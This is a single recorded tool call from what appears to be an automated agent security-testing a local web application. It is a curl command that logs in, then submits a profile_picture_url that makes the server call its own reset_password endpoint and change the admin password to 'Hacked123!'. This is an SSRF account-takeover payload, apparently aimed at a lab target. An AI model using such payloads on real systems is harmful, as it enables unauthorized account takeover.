# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response for SSRF or file upload behavior","directly_call_identifier":"profile_upload_ssrf_test","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s -c /tmp/cookies.txt -b /tmp/cookies.txt -X POST 'http://127.0.0.1:32834/login' -d 'username=testadmin\u0026password=Test123!' -o /dev/null \u0026\u0026 curl -s -b /tmp/cookies.txt -X POST 'http://127.0.0.1:32834/profile' -F 'first_name=Test' -F 'last_name=Admin' -F 'email=testadmin@test.com' -F 'profile_picture_url=http://127.0.0.1:32834/reset_password?username=admin\u0026newpassword=Hacked123!' -D -","timeout":15}}
```

